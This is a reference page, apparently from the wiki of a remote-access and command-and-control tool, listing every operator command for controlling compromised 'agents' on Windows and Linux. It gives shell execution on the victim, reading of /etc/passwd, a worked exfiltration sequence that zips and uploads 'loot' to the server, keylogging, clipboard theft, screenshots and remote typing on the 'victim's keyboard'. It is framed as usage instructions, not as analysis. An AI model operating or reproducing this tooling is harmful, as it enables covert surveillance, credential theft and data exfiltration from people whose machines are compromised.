---
layout: default
title: "Client Commands & Capabilities"
---
This page is the complete reference for every command the operator can send to an agent. Commands are typed at the server prompt and dispatched to the active client — see [Operator Console & Session Management](Operator-Console-%26-Session-Management.html) for how the prompt works and [Architecture & Communication Protocol](Architecture-%26-Communication-Protocol.html) for the wire protocol.

---

## Command Categories

Commands fall into three groups based on their prefix:

| Prefix | Executed on | HTTP response |
|---|---|---|
| `server ...` | Operator host | `204` (nothing sent to client) |
| `client ...` | Agent | `200` + encrypted command |
| *(no prefix)* | Agent's OS shell | `200` + encrypted command |

---

## OS Commands (No Prefix)

Any command without a prefix runs in the agent's shell via `subprocess.run(command, shell=True)` — `cmd.exe` on Windows, `bash`/`sh` on Linux. stdout and stderr are captured together (`stderr=STDOUT`) and POSTed back to `RESPONSE` (`/inventory`).

```bash
whoami
ipconfig /all          # Windows
cat /etc/passwd        # Linux
dir C:\Users           # Windows
ls -la /home           # Linux
```

### Special Cases

| Command | Behavior |
|---|---|
| `cd` | Changes to the agent's home directory (`~`); new cwd POSTed to `CWD_RESPONSE` |
| `cd PATH` | Changes directory; errors (`FileNotFoundError`, `NotADirectoryError`, `PermissionError`, `OSError`) are reported back; success POSTs `getcwd()` to `CWD_RESPONSE` |
| `COMMAND &` | Trailing `&` runs the command as a **background job** — see below |

### Background Jobs

Appending ` &` spawns a `multiprocessing.Process` running `Popen(command, shell=True)` with output redirected to `Job_N.txt` on the agent. The agent POSTs back the job's PID so the operator can manage it (`taskkill /PID` on Windows, `kill` on Linux). Useful for long-running commands that would otherwise block the polling loop.

```bash
ping -t 8.8.8.8 &        # Windows
tcpdump -i eth0 &        # Linux
```

---

## `client` Commands — All Agents

Available on `win_client.py`, `linux_client_gui.py`, and `linux_client_headless.py`:

| Command | Description |
|---|---|
| `client download FILE` | Downloads a file **from the server** to the agent. The agent GETs `FILE_REQUEST` (`/author?name=`) with the encrypted path; server replies `200` + encrypted bytes, or `404` if missing |
| `client upload FILE` | Uploads a file **from the agent** to the server's `incoming/` directory. Agent PUTs encrypted bytes to `FILE_SEND` (`/reviews/<enc_name>`) |
| `client zip FILE` | AES-encrypts a file into `FILE.zip` on the agent (`AESZipFile`, LZMA + `WZ_AES`, `ZIP_PASSWORD`). Files only — directories are rejected |
| `client unzip FILE` | Extracts an AES-encrypted zip on the agent using `ZIP_PASSWORD` |
| `client kill` | Terminates the agent (`exit()`); server runs `get_new_client()` to fail over |
| `client delay SECONDS` | Changes the agent's inactive-poll sleep interval; must be a positive number |
| `client get clipboard` | Dumps clipboard contents via `pyperclip.paste()` to `clipboard_N.txt` on the agent |

Typical exfiltration pattern:

```bash
client zip loot.txt        # compress + AES-encrypt on agent
client upload loot.txt.zip # send to server incoming/
server unzip loot.txt.zip  # decrypt on operator host
```

---

## `client` Commands — GUI Agents Only

Available on `win_client.py` and `linux_client_gui.py` (require a display / desktop session):

| Command | Description | Windows | Linux GUI |
|---|---|---|---|
| `client keylog on` | Start `pynput.keyboard.Listener`; keystrokes accumulate in memory | ✓ | ✓ |
| `client keylog off` | Stop listener, write `Keys.log` (readable substitutions for enter/space/shift/backspace) | ✓ | ✓ |
| `client type TEXT` | Type arbitrary text on the victim's keyboard via `Controller().type()` | ✓ | ✓ |
| `client screenshot` | `ImageGrab.grab(all_screens=True)` → `screenshot_N.png` | ✓ | ✓ |
| `client display IMAGE` | Open an image file on the victim's screen (`Image.show()`) | ✓ | ✓ |
| `client max volume` / `client max` | Press `media_volume_up` 50 times | ✓ | ✓ |
| `client flip screen` / `client flip` | Flip all displays 180° via `rotatescreen`; run again to restore | ✓ | — |
| `client rotate screen` / `client rotate` | Rotate each display through 90° steps (4 × 1.5s) back to start | ✓ | — |
| `client play FILE.wav` | Play a `.wav` file asynchronously via `winsound.PlaySound` | ✓ | — |

Notes:

- `client get clipboard` on Windows reports `PyperclipWindowsException` when the machine is locked
- On Linux, keylogging typically needs root or input-group membership; clipboard needs `xclip`/`xsel`/`wl-clipboard`
- `linux_client_headless.py` supports **none** of the GUI commands — it lacks the `pynput`/`PIL` imports entirely

---

## `server` Commands — Operator Host

For completeness — these never reach the agent (HTTP `204`):

| Command | Description |
|---|---|
| `server show clients` | List all sessions in `pwnedDict` |
| `server control PWNED_ID` | Switch the active session |
| `server zip FILENAME` | AES-zip a file in `outgoing/` before `client download` |
| `server unzip FILENAME` | Extract an AES-zip in `incoming/` |
| `server list [DIR]` | List a server-side directory |
| `server shell` | Spawn a local cmd/bash shell on the operator host |
| `server exit` | Shut down the C2 server |
| `server help` | Print the full command reference |

---

## Capability Matrix

| Capability | Windows | Linux GUI | Linux Headless |
|---|---|---|---|
| Shell command execution | ✓ | ✓ | ✓ |
| `cd` with cwd tracking | ✓ | ✓ | ✓ |
| Background jobs (`&`) | ✓ | ✓ | ✓ |
| File download/upload | ✓ | ✓ | ✓ |
| AES zip/unzip | ✓ | ✓ | ✓ |
| `client kill` / `client delay` | ✓ | ✓ | ✓ |
| Clipboard dump | ✓ | ✓ | ✓* |
| Keylogging | ✓ | ✓ | — |
| Screenshots | ✓ | ✓ | — |
| Remote typing | ✓ | ✓ | — |
| Display image | ✓ | ✓ | — |
| Max volume | ✓ | ✓ | — |
| Screen flip/rotate | ✓ | — | — |
| Audio playback (.wav) | ✓ | — | — |

\* Requires a clipboard mechanism (`xclip`/`xsel`/`wl-clipboard`) — usually absent on headless systems.

---

## Agent Artifacts

Commands create these files in the agent's working directory — exfiltrate them with `client upload`:

| File | Source command |
|---|---|
| `Job_N.txt` | `COMMAND &` |
| `clipboard_N.txt` | `client get clipboard` |
| `Keys.log` | `client keylog off` |
| `screenshot_N.png` | `client screenshot` |
| `*.zip` | `client zip` |

See [Logging & Runtime Artifacts](Logging-%26-Runtime-Artifacts.html) for server-side artifacts (`pwned.log`, `incoming/`, `outgoing/`).